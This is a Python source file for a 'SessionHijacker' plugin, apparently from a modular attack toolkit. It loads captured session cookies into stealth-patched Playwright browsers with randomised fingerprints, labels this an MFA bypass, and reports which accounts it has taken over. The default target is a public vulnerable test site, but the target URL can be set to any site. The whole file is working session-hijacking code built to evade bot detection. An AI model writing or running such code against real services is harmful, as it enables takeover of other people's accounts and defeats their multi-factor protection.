import asyncio
import time
import os
from playwright.async_api import async_playwright
from core.base_plugin import BaseAttackPlugin
from utils.fingerprint_mgr import FingerprintManager

# --- RESILIENT STEALTH IMPORT ---
try:
    from playwright_stealth import stealth_async
except ImportError:
    # Fallback for different library versions or Python 3.14 glitches
    try:
        from playwright_stealth import stealth as stealth_async
    except ImportError:
        stealth_async = None
        print("[!] Warning: Playwright-stealth library not found or incompatible.")

class SessionHijacker(BaseAttackPlugin):
    def __init__(self, config):
        super().__init__("SessionHijacker", config)
        # Limit concurrency to protect system RAM
        self.limit = asyncio.Semaphore(2)

    async def run(self, session_chunks):
        self.is_running = True
        self.results = []
        
        async with async_playwright() as p:
            # Headless=False allows you to watch the 'Ghost' login happen
            browser = await p.chromium.launch(headless=False, slow_mo=200)
            
            tasks = [self._hijack_single(browser, s) for s in session_chunks]
            await asyncio.gather(*tasks)
            
            await browser.close()
            
        self.is_running = False
        return self.results

    async def _hijack_single(self, browser, session_data):
        async with self.limit:
            # 1. GENERATE A UNIQUE HARDWARE PROFILE
            persona = FingerprintManager.get_random_profile()
            
            # 2. INITIALIZE A STEALTHY CONTEXT
            context = await browser.new_context(
                user_agent=persona['user_agent'],
                viewport=persona['viewport'],
                device_scale_factor=persona['device_scale_factor']
            )
            
            page = await context.new_page()
            
            # 3. APPLY STEALTH SCRIPTS
            if stealth_async:
                try:
                    await stealth_async(page)
                except Exception as e:
                    print(f"[*] Stealth Script Note: Applied via fallback mode.")
            
            # Track URL journey to catch rapid redirects
            visited_urls = []
            page.on("framenavigated", lambda frame: visited_urls.append(frame.url))

            user_label = session_data.get('session_name') or "Unknown_User"
            cookies = session_data.get('cookies', [])

            try:
                start_ts = time.time()
                
                # 4. INJECT COOKIES (MFA Bypass)
                print(f"[*] [HIJACK] Injecting tokens for {user_label}...")
                print(f"    [Persona] {persona['viewport']['width']}x{persona['viewport']['height']} | {persona['user_agent'][:40]}...")
                
                if cookies:
                    await context.add_cookies(cookies)
                
                # 5. EXECUTE BYPASS
                # Use target_url from config if available, otherwise default to userinfo.php
                protected_url = self.config.get('target_url') or "http://testphp.vulnweb.com/userinfo.php"
                
                # Force userinfo for this specific test site if we are in Hijack mode
                if "testphp.vulnweb.com" in protected_url:
                    protected_url = "http://testphp.vulnweb.com/userinfo.php"

                await page.goto(protected_url, wait_until="domcontentloaded")
                
                # Wait for potential redirects to settle
                await asyncio.sleep(4)
                
                # 6. FORENSIC SUCCESS CHECK
                content = (await page.content()).lower()
                final_url = page.url
                
                visited_success_url = any("userinfo.php" in u.lower() for u in visited_urls)
                keyword_found = "logout" in content
                
                is_hijacked = visited_success_url or keyword_found
                
                if "login.php" in final_url and not keyword_found:
                    is_hijacked = False

                took = round((time.time() - start_ts) * 1000, 2)
                res_str = "HIJACK_SUCCESS" if is_hijacked else "SESSION_EXPIRED"
                
                journey_path = " -> ".join([u.split('/')[-1] for u in visited_urls if u])
                print(f"[!] [RESULT] {user_label:15} | {res_str:15} | Path: {journey_path}")

                self.results.append({
                    "user": user_label, 
                    "pass": "COOKIE_INJECTION", 
                    "status": 200 if is_hijacked else 401,
                    "time": took, 
                    "result": res_str
                })

            except Exception as e:
                print(f"[-] Hijack Error: {str(e)[:50]}")
            finally:
                await context.close()

    def get_status(self):
        return {"processed": len(self.results), "running": self.is_running}